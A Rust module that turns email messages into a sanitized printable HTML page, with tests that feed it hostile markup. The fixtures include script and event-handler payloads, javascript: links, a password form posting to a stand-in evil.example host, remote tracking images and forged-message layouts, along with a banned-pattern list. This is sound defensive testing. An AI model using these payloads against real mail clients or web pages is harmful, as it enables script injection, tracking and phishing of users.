//! A message (or a conversation) as one self-contained HTML page to print. Everything in it comes from the sender and
//! is hostile: headers and file names are escaped, the body is reduced to formatting, and nothing may load or run.

use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::sync::LazyLock;

use chrono::{DateTime, Datelike, Local, Offset, Timelike, Utc};
use regex::Regex;

use crate::helpers::{exceeds_html_depth, strip_html_to_text};
use crate::html_safety::data_image_src;

/// What the page reads of a parsed message (the reference took mailparser's `ParsedMail`). pmb-mail fills it from
/// mail-parser: addresses are the header's display text (`"Name" <addr>`, one entry per header), `html` is the HTML
/// body with `cid:` references already turned into `data:` URLs, `text` the plain body.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct PrintMail {
    pub from: Vec<String>,
    pub to: Vec<String>,
    pub cc: Vec<String>,
    pub date: Option<DateTime<Utc>>,
    pub subject: Option<String>,
    pub html: Option<String>,
    pub text: Option<String>,
    pub attachments: Vec<PrintAttachment>,
    pub message_id: Option<String>,
    pub in_reply_to: Option<String>,
    /// The References header; several values joined with spaces.
    pub references: Option<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PrintAttachment {
    pub filename: Option<String>,
    pub size: u64,
    /// MD5 of the content, as mailparser gave it; only compared, never shown.
    pub checksum: Option<String>,
}

#[derive(Debug, Clone, Default, PartialEq)]
pub struct PrintableMessage {
    pub parsed: PrintMail,
    /// Used when the message has no readable Date header.
    pub internal_date: Option<DateTime<Utc>>,
    /// Where the printed copy was found.
    pub folders: Vec<String>,
    /// Remarks of this server about the message, shown with its headers.
    pub notes: Vec<String>,
}

const CSP: &str = "default-src 'none'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'";

// What of a sender's styling is kept on paper: no colour, size, font, width or sideways offset (each can make text
// disappear), and spacing only in small amounts (a large spacer can stage a second "message" on a new page).
fn print_style(property: &str) -> Option<&'static Regex> {
    let spacing =
        regex!(r"(?i)^(0|([0-9]|[1-3][0-9]|4[0-8])(\.[0-9]+)?(px|pt)|[0-3](\.[0-9]+)?em)$");
    let border = regex!(
        r"(?i)^(none|0|[1-4](px|pt) (solid|dashed|dotted|double)( (#[0-9a-f]{3,8}|[a-z]+|rgb\([0-9, ]+\)))?)$"
    );
    Some(match property {
        "margin-top" | "margin-bottom" | "padding-top" | "padding-bottom" => spacing,
        "line-height" => regex!(r"(?i)^(normal|[12](\.[0-9]+)?|[12][0-9][0-9]%)$"),
        "text-align" => regex!(r"(?i)^(left|right|center|justify|start|end)$"),
        "text-decoration" => regex!(r"(?i)^(none|underline|line-through)$"),
        "font-weight" => regex!(r"(?i)^(normal|bold|bolder|lighter|[1-9]00)$"),
        "font-style" => regex!(r"(?i)^(normal|italic|oblique)$"),
        "vertical-align" => {
            regex!(r"(?i)^(baseline|sub|super|top|middle|bottom|text-top|text-bottom)$")
        }
        "border" | "border-top" | "border-right" | "border-bottom" | "border-left" => border,
        _ => return None,
    })
}

// The line at the left of .mail-body is how a reader tells what the sender wrote from what this server wrote: it is
// the body's own border, which nothing inside can reach (the body is clipped to its box), and it runs on across pages.
// Indenting elements stop indenting after five levels, so nesting cannot push text off the page.
const INDENTING: &str = ":is(ul, ol, blockquote, dd)";

static STYLE: LazyLock<String> = LazyLock::new(|| {
    format!(
        r#"
body {{ font-family: Helvetica, Arial, sans-serif; font-size: 11pt; line-height: 1.4; margin: 16px; color: #000; background: #fff; }}
.message + .message {{ break-before: page; page-break-before: always; }}
.notice {{ border: 1px solid #000; padding: 4px 10px; margin: 0 0 12px; }}
.notice p {{ margin: 2px 0; }}
.position {{ font-weight: bold; margin: 0 0 6px; }}
.headers {{ border-collapse: collapse; margin-bottom: 12px; overflow-wrap: anywhere; }}
.headers th {{ text-align: left; vertical-align: top; padding: 0 12px 2px 0; white-space: nowrap; }}
.headers td {{ vertical-align: top; padding: 0 0 2px 0; }}
.mail-body {{ display: flow-root; overflow: clip; overflow-wrap: anywhere; border-top: 1px solid #999; border-left: 3pt solid #000; padding: 12px 18pt 4px 10pt; }}
.mail-body, .mail-body * {{ color: #000 !important; background: transparent !important; }}
.mail-body * {{ max-width: 100% !important; }}
.mail-body img {{ height: auto !important; max-height: 120mm; object-fit: contain; }}
.mail-body table {{ table-layout: fixed; width: 100% !important; border-collapse: collapse; }}
.mail-body :is(td, th) {{ overflow-wrap: anywhere; white-space: normal; }}
.mail-body h1 {{ font-size: 18pt; }}
.mail-body h2 {{ font-size: 15pt; }}
.mail-body h3 {{ font-size: 13pt; }}
.mail-body h4 {{ font-size: 11pt; }}
.mail-body h5 {{ font-size: 10pt; }}
.mail-body :is(h6, small, sub, sup) {{ font-size: 9pt; }}
.mail-body :is(code, pre) {{ font-size: 10pt; }}
.mail-body :is(ul, ol) {{ padding-left: 20pt; }}
.mail-body blockquote {{ margin: 6pt 0; padding-left: 10pt; }}
.mail-body dd {{ margin-left: 12pt; }}
.mail-body {} {{ margin-left: 0 !important; padding-left: 0 !important; }}
.mail-body a[href]::after {{ content: " [" attr(href) "]"; direction: ltr; unicode-bidi: isolate-override; }}
.mail-body pre, .plain {{ white-space: pre-wrap; }}
.plain {{ font-family: inherit; margin: 0; }}
.attachments {{ border-top: 1px solid #999; margin-top: 12px; overflow-wrap: anywhere; }}
.attachments h2 {{ font-size: 11pt; }}
@page {{ margin: 15mm; }}
@media print {{ body {{ margin: 0; }} }}
"#,
        [INDENTING; 6].join(" ")
    )
});

/// `& < > " '` as entities.
pub fn escape_text(value: &str) -> String {
    value
        .replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
        .replace('\'', "&#39;")
}

// One line of a header or a file name. Direction overrides are dropped: they make "fdp.exe" read as "exe.pdf".
fn line(value: &str) -> String {
    let without_overrides =
        regex!(r"[\x{200e}\x{200f}\x{202a}-\x{202e}\x{2066}-\x{2069}]").replace_all(value, "");
    let flat =
        regex!(r"[\x00-\x1f\x7f-\x{9f}\x{2028}\x{2029}]+").replace_all(&without_overrides, " ");
    escape_text(flat.trim())
}

/// A URL as a browser reads it: tabs and newlines anywhere, and controls and spaces at the ends, are ignored.
pub fn browser_url(raw: &str) -> String {
    let value: String = raw
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    value.trim_matches(|c: char| c <= '\u{20}').to_owned()
}

fn filter_style(style: &str) -> Option<String> {
    // "!important" would outrank this page's own rules.
    let style = regex!(r"![^;]*").replace_all(style, "");
    let mut kept = Vec::new();
    let (mut start, mut depth, mut quote) = (0, 0i32, None::<char>);
    let mut declarations = Vec::new();
    for (index, ch) in style.char_indices() {
        match (quote, ch) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), _) => {}
            (None, '"' | '\'') => quote = Some(ch),
            (None, '(') => depth += 1,
            (None, ')') => depth -= 1,
            (None, ';') if depth <= 0 => {
                declarations.push(&style[start..index]);
                start = index + 1;
            }
            _ => {}
        }
    }
    declarations.push(&style[start..]);
    for declaration in declarations {
        let Some((property, value)) = declaration.split_once(':') else {
            continue;
        };
        let (property, value) = (property.trim().to_lowercase(), value.trim());
        if print_style(&property).is_some_and(|pattern| pattern.is_match(value)) {
            kept.push(format!("{property}:{value}"));
        }
    }
    (!kept.is_empty()).then(|| kept.join(";"))
}

static SANITIZER: LazyLock<ammonia::Builder<'static>> = LazyLock::new(|| {
    let mut builder = ammonia::Builder::empty();
    builder
        .tags(HashSet::from([
            "p",
            "br",
            "hr",
            "div",
            "span",
            "b",
            "i",
            "u",
            "s",
            "strike",
            "sub",
            "sup",
            "small",
            "strong",
            "em",
            "a",
            "img",
            "ul",
            "ol",
            "li",
            "dl",
            "dt",
            "dd",
            "h1",
            "h2",
            "h3",
            "h4",
            "h5",
            "h6",
            "blockquote",
            "code",
            "pre",
            "center",
            "table",
            "caption",
            "thead",
            "tbody",
            "tfoot",
            "tr",
            "th",
            "td",
        ]))
        .clean_content_tags(HashSet::from([
            "script", "style", "textarea", "option", "title", "noscript", "iframe", "svg",
        ]))
        .tag_attributes(HashMap::from([
            ("a", HashSet::from(["href"])),
            ("img", HashSet::from(["src", "alt", "width", "height"])),
            ("td", HashSet::from(["colspan", "rowspan"])),
            ("th", HashSet::from(["colspan", "rowspan"])),
        ]))
        .tag_attribute_values(HashMap::new())
        .set_tag_attribute_values(HashMap::new())
        .generic_attributes(HashSet::from(["style", "dir"]))
        .url_schemes(HashSet::from(["http", "https", "mailto", "data"]))
        // Also refuses protocol-relative ("//host") addresses.
        .url_relative(ammonia::UrlRelative::Deny)
        .link_rel(None)
        .attribute_filter(|element, attribute, value| match (element, attribute) {
            // The address is printed, so it is written as a browser would read it: direction overrides, controls and
            // look-alike host names come out encoded. One that cannot be read is dropped.
            ("a", "href") => {
                let href = browser_url(value);
                if !regex!(r"(?i)^(https?|mailto):").is_match(&href) {
                    return None;
                }
                url::Url::parse(&href)
                    .ok()
                    .map(|url| Cow::Owned(url.to_string()))
            }
            // Only an embedded raster image survives (cid: references are data: URLs by now).
            ("img", "src") => {
                let src = browser_url(value);
                data_image_src().is_match(&src).then_some(Cow::Owned(src))
            }
            (_, "style") => filter_style(value).map(Cow::Owned),
            _ => Some(Cow::Borrowed(value)),
        });
    builder
});

const NESTING_LIMIT: usize = 100;
const VOID_TAGS: [&str; 3] = ["br", "hr", "img"];
// ammonia and its parser grow faster than linearly on markup nested many thousands deep; real mail nests tens.
const DEPTH_GATE: usize = 1000;

// Over ammonia's own output, where every element is closed and every "<" in text is escaped: elements nested deeper
// than the limit are unwrapped (their text stays) and an image without a source is dropped.
pub(crate) fn limit_nesting(html: &str) -> String {
    let mut out = String::with_capacity(html.len());
    let mut open: Vec<bool> = Vec::new();
    let mut last = 0;
    let tag = regex!(r#"<(/?)([a-zA-Z][a-zA-Z0-9]*)((?:\s+[^\s"'>/=]+(?:="[^"]*")?)*)\s*/?>"#);
    for caps in tag.captures_iter(html) {
        let (Some(whole), closing) = (caps.get(0), &caps[1] == "/") else {
            continue;
        };
        out.push_str(&html[last..whole.start()]);
        last = whole.end();
        let name = caps[2].to_ascii_lowercase();
        let keep = if closing {
            open.pop().unwrap_or(true)
        } else {
            let keep = open.len() < NESTING_LIMIT
                && (name != "img" || regex!(r#"\ssrc=""#).is_match(&caps[3]));
            if !VOID_TAGS.contains(&name.as_str()) {
                open.push(keep);
            }
            keep
        };
        if keep {
            out.push_str(whole.as_str());
        }
    }
    out.push_str(&html[last..]);
    out
}

fn sanitize_body(html: &str) -> String {
    if exceeds_html_depth(html, DEPTH_GATE) {
        // shortcut: hostile nesting is printed as its text only; a tree walker could keep its formatting.
        return format!(
            "<pre class=\"plain\">{}</pre>",
            escape_text(&strip_html_to_text(Some(html)).unwrap_or_default())
        );
    }
    limit_nesting(&SANITIZER.clean(html).to_string())
}

fn addresses(values: &[String]) -> String {
    values
        .iter()
        .filter(|value| !value.is_empty())
        .cloned()
        .collect::<Vec<_>>()
        .join(", ")
}

// This computer's clock, with the offset written out so a printed page stays unambiguous.
fn local_date_time(value: Option<DateTime<Utc>>) -> String {
    let Some(value) = value else {
        return String::new();
    };
    let local = value.with_timezone(&Local);
    let offset = local.offset().fix().local_minus_utc() / 60;
    format!(
        "{}-{:02}-{:02} {:02}:{:02} (UTC{}{:02}:{:02})",
        local.year(),
        local.month(),
        local.day(),
        local.hour(),
        local.minute(),
        if offset < 0 { "-" } else { "+" },
        offset.abs() / 60,
        offset.abs() % 60
    )
}

fn file_size(bytes: u64) -> String {
    if bytes < 1024 {
        format!("{bytes} B")
    } else if bytes < 1024 * 1024 {
        format!("{:.1} KB", bytes as f64 / 1024.0)
    } else {
        format!("{:.1} MB", bytes as f64 / (1024.0 * 1024.0))
    }
}

fn subject_or_default(subject: Option<&str>) -> &str {
    subject.filter(|s| !s.is_empty()).unwrap_or("(no subject)")
}

fn render_message(message: &PrintableMessage, index: usize, total: usize) -> String {
    let parsed = &message.parsed;
    let mut headers: Vec<(&str, String)> = vec![
        ("From", addresses(&parsed.from)),
        ("To", addresses(&parsed.to)),
        ("Cc", addresses(&parsed.cc)),
        (
            "Date",
            local_date_time(parsed.date.or(message.internal_date)),
        ),
        (
            "Subject",
            subject_or_default(parsed.subject.as_deref()).to_owned(),
        ),
        ("Folder", message.folders.join(", ")),
    ];
    headers.extend(message.notes.iter().map(|note| ("Note", note.clone())));
    let rows = headers
        .iter()
        .filter(|(_, value)| !value.is_empty())
        .map(|(name, value)| format!("<tr><th>{name}</th><td>{}</td></tr>", line(value)))
        .collect::<Vec<_>>()
        .join("\n");
    let body = match parsed.html.as_deref().filter(|html| !html.is_empty()) {
        Some(html) => sanitize_body(html),
        None => format!(
            "<pre class=\"plain\">{}</pre>",
            escape_text(parsed.text.as_deref().unwrap_or(""))
        ),
    };
    let attachments = parsed
        .attachments
        .iter()
        .map(|attachment| {
            let name = attachment
                .filename
                .as_deref()
                .filter(|n| !n.is_empty())
                .unwrap_or("(unnamed)");
            format!("<li>{} ({})</li>", line(name), file_size(attachment.size))
        })
        .collect::<Vec<_>>()
        .join("\n");
    let attachments = if attachments.is_empty() {
        String::new()
    } else {
        format!(
            "<section class=\"attachments\">\n<h2>Attachments</h2>\n<ul>\n{attachments}\n</ul>\n</section>\n"
        )
    };
    format!(
        "<article class=\"message\">\n<p class=\"position\">Message {} of {total}. Everything beside the vertical line is the message text.</p>\n<table class=\"headers\">\n{rows}\n</table>\n<div class=\"mail-body\">\n{body}\n</div>\n{attachments}</article>",
        index + 1
    )
}

/// The page. `notices` says what a conversation export left out; it goes above the first message.
pub fn render_printable_html(messages: &[PrintableMessage], notices: &[String]) -> String {
    let title = line(subject_or_default(
        messages.first().and_then(|m| m.parsed.subject.as_deref()),
    ));
    let notice = if notices.is_empty() {
        String::new()
    } else {
        let lines = notices
            .iter()
            .map(|notice| format!("<p>{}</p>", line(notice)))
            .collect::<Vec<_>>()
            .join("\n");
        format!("<div class=\"notice\">\n{lines}\n</div>\n")
    };
    let articles = messages
        .iter()
        .enumerate()
        .map(|(index, message)| render_message(message, index, messages.len()))
        .collect::<Vec<_>>()
        .join("\n");
    format!(
        "<!DOCTYPE html>\n<html>\n<head>\n<meta charset=\"utf-8\">\n<meta http-equiv=\"Content-Security-Policy\" content=\"{CSP}\">\n<title>{title}</title>\n<style>{}</style>\n</head>\n<body>\n{notice}{articles}\n</body>\n</html>\n",
        *STYLE
    )
}

/// The sanitized bodies of a rendered page, for tests.
#[cfg(test)]
fn bodies_of(page: &str) -> Vec<String> {
    regex!(r#"(?s)<div class="mail-body">\n(.*?)\n</div>\n(?:<section|</article>)"#)
        .captures_iter(page)
        .map(|caps| caps[1].to_owned())
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

    fn html_message(html: &str) -> PrintableMessage {
        PrintableMessage {
            parsed: PrintMail {
                from: vec!["bob@example.com".into()],
                to: vec!["owner@example.com".into()],
                subject: Some("Plan".into()),
                html: Some(html.into()),
                ..PrintMail::default()
            },
            ..PrintableMessage::default()
        }
    }

    fn page_of(html: &str) -> String {
        render_printable_html(&[html_message(html)], &[])
    }

    #[test]
    fn the_page_keeps_the_text_and_drops_everything_that_could_run_load_or_submit() {
        // mailparser had already turned the cid: image into a data: URL.
        let hostile = format!(
            r#"<html><head><title>head title</title><meta http-equiv="refresh" content="0;url=https://evil.example/m">
<base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/a.css">
<style>@import url(https://evil.example/i.css); body{{background:url(https://evil.example/bg)}}</style></head>
<body onload="steal()"><script>alert("pwn")</script><p onclick="steal()" style="color:red;background:url(https://evil.example/c);margin-top:-900px;margin:0 0 -800px;vertical-align:900px;position:fixed">Zażółć gęślą jaźń</p>
<form action="https://evil.example/f"><input name="password"><button>Send</button></form>
<iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o"></object><embed src="https://evil.example/e">
<img src="https://evil.example/pixel.gif"><img src="//evil.example/rel.gif"><img src=" data:image/svg+xml;base64,PHN2Zz4=">
<img src="file:///etc/passwd"><img srcset="https://evil.example/set 1x"><video src="https://evil.example/v"></video>
<svg><image href="https://evil.example/svg"/></svg><div style="font-family:x;width:expression(alert(1))">d</div>
<table background="https://evil.example/tb"><tr><td>cell</td></tr></table>
<a href="javascript:alert(1)">js</a><a href="/relative">rel</a><a href="https://example.com/ok">ok link</a>
<img src="data:image/png;base64,{PNG}" alt="logo"></body></html>"#
        );
        let mut message = html_message(&hostile);
        message.parsed.from = vec![r#""<img src=x onerror=alert(1)>" <alice@example.com>"#.into()];
        message.parsed.cc = vec![r#""Carol \"C\"" <carol@example.com>"#.into()];
        message.parsed.subject = Some("</title><script>alert(2)</script> Zażółć".into());
        message.parsed.date = "2026-03-03T10:15:00Z".parse().ok();
        message.parsed.attachments = vec![
            PrintAttachment {
                filename: Some("logo.png".into()),
                size: 70,
                checksum: None,
            },
            PrintAttachment {
                filename: Some("<b>evil\u{202E}fdp.exe".into()),
                size: 2048,
                checksum: None,
            },
        ];
        let html = render_printable_html(&[message], &[]);

        assert!(html.contains(r#"<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'">"#));
        assert_eq!(html.matches("<meta ").count(), 2, "only charset and CSP");
        for banned in [
            r"(?i)<script",
            r"(?i)<form",
            r"(?i)<input",
            r"(?i)<button",
            r"(?i)<iframe",
            r"(?i)<object",
            r"(?i)<embed",
            r"(?i)<link",
            r"(?i)<base",
            r"(?i)<svg",
            r"(?i)<video",
            r"evil\.example",
            r"(?i)<[^>]*\son[a-z]+\s*=",
            r"(?i)javascript:",
            r"(?i)url\(",
            r"(?i)expression\(",
            r"(?i)@import",
            r"(?i)file:",
            r"(?i)srcset",
            r#"href="/relative""#,
            r"head title",
            r"position:",
            r#"margin[^;"]*:[^;"]*-\d"#,
            r"vertical-align:\s*\d",
        ] {
            assert!(!Regex::new(banned).unwrap().is_match(&html), "{banned}");
        }
        assert!(html.contains("Zażółć gęślą jaźń"));
        assert!(html.contains(r#"href="https://example.com/ok""#));
        assert!(
            html.contains(&format!(r#"src="data:image/png;base64,{PNG}""#)),
            "the cid image is embedded"
        );
        assert_eq!(
            html.matches("<img ").count(),
            1,
            "every other image is gone"
        );
        assert!(html.contains("&lt;img src=x onerror=alert(1)&gt;"));
        assert!(html.contains("&lt;/title&gt;&lt;script&gt;alert(2)&lt;/script&gt; Zażółć"));
        assert!(
            html.contains("<li>&lt;b&gt;evilfdp.exe (2.0 KB)</li>"),
            "name escaped, direction override dropped"
        );
        assert!(
            Regex::new(r"<th>Date</th><td>2026-03-0[34] \d\d:\d\d \(UTC[+-]\d\d:\d\d\)</td>")
                .unwrap()
                .is_match(&html)
        );
        assert!(html.contains("<th>Cc</th>"));
    }

    #[test]
    fn a_plain_text_message_is_escaped_and_messages_are_separated_by_page_breaks() {
        let plain = |subject: &str, body: &str| PrintableMessage {
            parsed: PrintMail {
                from: vec!["bob@example.com".into()],
                subject: Some(subject.into()),
                text: Some(body.into()),
                ..PrintMail::default()
            },
            ..PrintableMessage::default()
        };
        let mut first = plain("one", "<script>x</script> & zażółć");
        first.internal_date = "2026-01-02T03:04:00Z".parse().ok();
        let html = render_printable_html(&[first, plain("two", "second")], &[]);
        assert!(html.contains("&lt;script&gt;x&lt;/script&gt; &amp; zażółć"));
        assert_eq!(html.matches("<article class=\"message\">").count(), 2);
        assert!(html.contains(".message + .message { break-before: page;"));
        assert!(html.find(">one<") < html.find(">two<"));
        assert!(
            Regex::new(r"<th>Date</th><td>2026-01-0[12] ")
                .unwrap()
                .is_match(&html)
        );
        assert!(!html.contains("<th>Cc</th>"));
    }

    #[test]
    fn a_body_cannot_stage_a_second_message() {
        let forged = r#"<p>See you.</p><div style="height:232mm"></div><div style="margin-top:900px;padding-top:900px;margin:900px 0;line-height:90;border-top:900px solid white;width:1px">x</div>
</div></article><article class="message"><p class="position">Message 2 of 2.</p><table class="headers"><tr><th style="padding:0 12px 2px 0">From</th><td>owner@example.com</td></tr></table>
<div class="mail-body" style="border-left:0">I agree to pay.</div>"#;
        let mut message = html_message(forged);
        message.folders = vec!["INBOX".into()];
        let page = render_printable_html(&[message], &[]);
        assert_eq!(page.matches("<article ").count(), 1);
        assert_eq!(page.matches("class=\"position\"").count(), 1);
        assert!(page.contains("<p class=\"position\">Message 1 of 1."));
        assert!(page.contains("<th>Folder</th><td>INBOX</td>"));
        let body = &bodies_of(&page)[0];
        assert!(body.contains("I agree to pay."));
        assert!(
            !Regex::new("class=|height|width|900|margin|padding")
                .unwrap()
                .is_match(body),
            "{body}"
        );
        assert!(
            Regex::new(r"\.mail-body \{[^}]*overflow: clip;[^}]*border-left: 3pt solid #000;")
                .unwrap()
                .is_match(&page)
        );
    }

    #[test]
    fn print_output_cannot_be_made_invisible_and_shows_where_links_go() {
        let sneaky = r#"<p style="color:#fff;background-color:#000;font-size:0;font-family:Wingdings">a</p><p style="color: white !important; font-size: 1px !important">b</p>
<div style="line-height:0;margin-left:100000px;text-indent:-9999px;padding-left:99999px">c</div><span style="margin-top:4px !important;text-align:center!/**/important">d</span>
<font color="white">e</font><a href="https://evil.example/pay" style="color:#fff">https://bank.example</a>"#;
        let page = page_of(sneaky);
        let body = &bodies_of(&page)[0];
        assert!(!Regex::new("color|font-size|font-family|line-height|margin-left|text-indent|padding-left|important|!").unwrap().is_match(body), "{body}");
        assert!(
            body.contains(r#"<span style="margin-top:4px;text-align:center">d</span>"#),
            "{body}"
        );
        assert!(page.contains(".mail-body, .mail-body * { color: #000 !important;"));
        assert!(page.contains(r#".mail-body a[href]::after { content: " [" attr(href) "]";"#));
    }

    #[test]
    fn tables_long_words_and_sender_widths_cannot_push_text_off_the_page() {
        let wide = format!(
            r#"<table width="3000" style="width:3000px;white-space:nowrap;table-layout:auto"><tr>{}</tr></table>"#,
            r#"<td width="400" nowrap style="min-width:400px;white-space:nowrap">cell</td>"#
                .repeat(90)
        );
        let page = page_of(&wide);
        let body = &bodies_of(&page)[0];
        assert_eq!(body.matches("<td>cell</td>").count(), 90);
        assert!(
            !Regex::new("width|nowrap|table-layout")
                .unwrap()
                .is_match(body)
        );
        assert!(page.contains(".mail-body table { table-layout: fixed; width: 100% !important;"));
        assert!(
            page.contains(
                ".mail-body :is(td, th) { overflow-wrap: anywhere; white-space: normal; }"
            )
        );
        assert!(page.contains(".mail-body pre, .plain { white-space: pre-wrap;"));
        assert!(
            Regex::new(r"\.mail-body \{[^}]*overflow-wrap: anywhere;")
                .unwrap()
                .is_match(&page)
        );
        assert!(page.contains(&format!(
            ".mail-body {} {{ margin-left: 0 !important;",
            [INDENTING; 6].join(" ")
        )));
    }

    #[test]
    fn a_link_target_is_printed_the_way_a_browser_reads_it() {
        let links = "<a href=\"https://example.com/\u{202E}gpj.exe\">one</a><a href=\"https://ex\u{0430}mple.com/a b\">two</a><a href=\"mailto:bob@example.com?subject=\u{2066}x\">three</a><a href=\"http://[bad\">four</a><a href=\"https://\">five</a>";
        let body = bodies_of(&page_of(links)).remove(0);
        let hrefs: Vec<String> = Regex::new(r#"href="([^"]*)""#)
            .unwrap()
            .captures_iter(&body)
            .map(|c| c[1].to_owned())
            .collect();
        assert_eq!(hrefs.len(), 3, "{body}");
        assert_eq!(hrefs[0], "https://example.com/%E2%80%AEgpj.exe");
        assert!(
            Regex::new(r"^https://xn--[a-z0-9-]+\.com/a%20b$")
                .unwrap()
                .is_match(&hrefs[1]),
            "{}",
            hrefs[1]
        );
        assert_eq!(hrefs[2], "mailto:bob@example.com?subject=%E2%81%A6x");
        for text in ["four", "five"] {
            assert!(body.contains(&format!("<a>{text}</a>")), "{text}");
        }
    }

    #[test]
    fn nesting_is_limited_and_imageless_imgs_are_dropped() {
        let deep = format!("{}deep{}", "<div>".repeat(150), "</div>".repeat(150));
        let body = bodies_of(&page_of(&deep)).remove(0);
        assert_eq!(body.matches("<div>").count(), NESTING_LIMIT);
        assert_eq!(body.matches("</div>").count(), NESTING_LIMIT);
        assert!(body.contains("deep"));
        let siblings = "<p>x".repeat(150);
        assert_eq!(
            bodies_of(&page_of(&siblings))[0].matches("<p>").count(),
            150
        );
        let hostile = format!("{}x", "<div>".repeat(5000));
        assert!(bodies_of(&page_of(&hostile))[0].starts_with("<pre class=\"plain\">"));
    }
}
